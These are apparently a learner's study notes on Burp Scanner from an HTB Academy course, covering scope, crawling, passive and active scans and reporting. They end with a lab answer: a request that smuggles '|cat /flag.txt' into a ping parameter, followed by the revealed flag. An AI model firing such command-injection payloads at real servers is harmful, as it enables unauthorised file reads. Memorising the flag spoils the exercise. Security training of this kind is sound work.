Burp Scanner: Study Notes
HTB Academy, CPTS path. Quick-reference summary of the "Burp Scanner" section of the Web Proxies module.
1. Overview
• Burp Scanner finds many types of web vulnerabilities. It has two parts:
    ◦ a Crawler, which builds the website structure
    ◦ a Scanner, which does passive and active scanning
• It is a Pro-only feature and is not in Community. Given its scope and advanced features, it is treated as an enterprise-level paid tool.
2. Target Scope
Ways to start a scan
1. Scan a specific request from Proxy History: right-click it, then choose Scan (to configure it first) or Passive/Active Scan (to start quickly with defaults).
2. Start a new scan on a set of targets: click New Scan on the Dashboard tab.
3. Scan items in scope.
Working with scope
• Target Scope defines what is included or excluded. It works with all Burp features.
• Burp can be limited to in-scope items only, which saves resources by ignoring out-of-scope URLs.
• Target > Site map lists every directory and file Burp has seen in requests through the proxy.
• Add to scope: right-click an item in the site map > Add to scope.
    ◦ When you add the first item, Burp offers to restrict its features to in-scope items only.
• Exclude items: right-click an in-scope item > Remove from scope. Exclude anything dangerous to scan or that could end your session, such as a logout function.
• Target > Scope shows scope details. You can add or remove items there and use advanced scope control with regex include/exclude patterns.
3. Crawler
• Go to the Dashboard, click New Scan. The scan is pre-filled with your in-scope items.
• Two scan options:
Option
What it does
Crawl
Builds a map of the site only
Crawl and Audit
Crawls, then runs the scanner (vulnerability scanning)
• A web crawler follows links on pages, accesses forms, and examines the requests it makes, building a full map of the target.
• Note: a crawl only follows links found on the page you specify and pages found from it. It does not fuzz for unreferenced pages like dirbuster or ffuf do. Use Burp Intruder or Content Discovery for that, then add results to scope.
Configuring a crawl
• Scan configuration tab: click New for a custom config (crawl speed or limit, whether Burp tries login forms, and more), or Select from library for presets such as Crawl limit - 10 minutes and Crawl strategy - fastest.
• Application login tab: add credentials for Burp to try in login forms, or record a manual login in the pre-configured browser so Burp can replay the steps. This matters for authenticated scans, which reach parts of the app Burp otherwise can't. Leave empty if you have no credentials.
• Click OK to start.
Monitoring
• Progress shows on the Dashboard under Tasks.
• View details shows more, and the gear icon customizes the scan.
• When done, the task shows Crawl Finished. Check Target > Site map for the updated map.
4. Passive Scanner
• A Passive Scan sends no new requests. It analyzes the source of pages already visited.
• Good for quick analysis, such as missing HTML tags or potential DOM-based XSS.
• It can only suggest potential vulnerabilities, since it doesn't test them. Each finding has a Confidence level that helps with prioritizing.
• To run only a passive scan: select the target in the Site map or a request in Proxy History, right-click, and choose Do passive scan or Passively scan this target.
• Review results by clicking View details on the task and opening the Issue activity tab, or via the Issue activity pane on the Dashboard.
• Example findings: Cookie without HttpOnly flag set and Frameable response (potential Clickjacking), both severity Information.
How to prioritize: look for High severity with Certain confidence. For very sensitive apps, review all levels, focusing on High severity with Certain/Firm confidence.
5. Active Scanner
The most powerful part of Burp Scanner. An active scan:
1. Runs a Crawl and a web fuzzer (like dirbuster/ffuf) to find all possible pages.
2. Runs a Passive Scan on every identified page.
3. Sends requests to verify each vulnerability the passive scan found.
4. Performs JavaScript analysis to find more potential issues.
5. Fuzzes insertion points and parameters for common vulnerabilities such as XSS, Command Injection and SQL Injection.
• Considered one of the best tools in the field, and frequently updated by Burp's research team.
Starting an active scan
• Right-click a request in Proxy History > Do active scan, or
• Dashboard > New Scan and choose Crawl and Audit.
Configuration
• Crawl configurations (as above).
• Audit configurations: choose which vulnerability types to check (default: all), where payloads are inserted, and more.
• Select from library: the demo uses Audit checks - critical issues only, since the goal is High-severity issues that could give control of the back-end server.
• Login details can be added, as with the crawl.
Monitoring and results
• The active scan takes much longer than crawl or passive scans.
• View requests being sent via View details > Logger tab, or the Logger tab in Burp (shows all requests through or made by Burp).
• When finished, open Issue activity on the Dashboard and filter by High severity and Certain confidence.
• Demo finding: OS command injection (High severity, Firm confidence) via the ip parameter, using the pipe character.
• Open the issue to read the advisory and view the request and response, which show whether and how it can be exploited.
6. Reporting
1. Go to Target > Site map and right-click your target.
2. Choose Issue > Report issues for this host.
3. Pick the export type and the information to include.
4. Open the exported report in any browser.
• Reports are organized and can be filtered by severity and confidence.
• They include proof-of-concept details and remediation advice.
• Never submit a tool-generated report as the final deliverable. Use it as appendix or raw data for clients who need it for remediation or to import into a tracking dashboard. Write your own detailed report.
7. Passive vs. Active Scan Comparison

Passive Scan
Active Scan
Sends new requests
No
Yes
Method
Analyzes pages already visited
Crawl, fuzz, verify, and fuzz insertion points
Verifies findings
No, only suggests potential issues
Yes, sends requests to confirm
Speed
Quick
Much slower
Best for
Quick analysis of a target
Thorough testing for XSS, command injection, SQLi, etc.
Right-click option
Do passive scan
Do active scan
8. Quick Reference
Task
How
Quick scan from history
Right-click request > Passive/Active Scan
Configure a scan
Dashboard > New Scan
Add to scope
Site map > right-click > Add to scope
Exclude from scope
Right-click in-scope item > Remove from scope
View scope details
Target > Scope
See scan progress
Dashboard > Tasks
See sent requests
Logger tab
Review findings
Dashboard > Issue activity
Export report
Site map > Issue > Report issues for this host
9. Key Takeaways
1. Burp Scanner is Pro-only. It combines a Crawler and a passive and active Scanner.
2. Define scope first, and exclude risky items like logout functions.
3. Crawl maps links only. It does not discover unreferenced pages (use Intruder or Content Discovery).
4. Passive scans analyze existing traffic and suggest issues. Active scans verify them and are much slower.
5. Prioritize High severity + Certain/Firm confidence findings.
6. Authenticated scanning (credentials or a recorded login) reaches more of the app.
7. Always review the request and response for an issue to judge exploitability.
8. Never hand over an exported report as your final deliverable. Use it as appendix data.
10. Quick Review Questions
• Is Burp Scanner available in Community?
• What is the difference between Crawl and Crawl and Audit?
• Why exclude a logout function from scope?
• What does a passive scan do differently from an active scan?
• Which severity and confidence combination should you prioritize?
• What five things does an active scan do?
• What vulnerability did the demo active scan find, and in which parameter?
• Why shouldn't you submit Burp's exported report as your final report?

Question 1
Run ZAP Scanner on the target above to identify directories and potential vulnerabilities. Once you find the high-level vulnerability, try to use it to read the flag at '/flag.txt'
IN REAPER:
reguest
GET /devtools/ping.php?ip=127.0.0.1%7ccat%20/flag.txt HTTP/1.1
Host: 154.57.164.78:41168
reponse
 HTB{5c4nn3r5_f1nd_vuln5_w3_m155}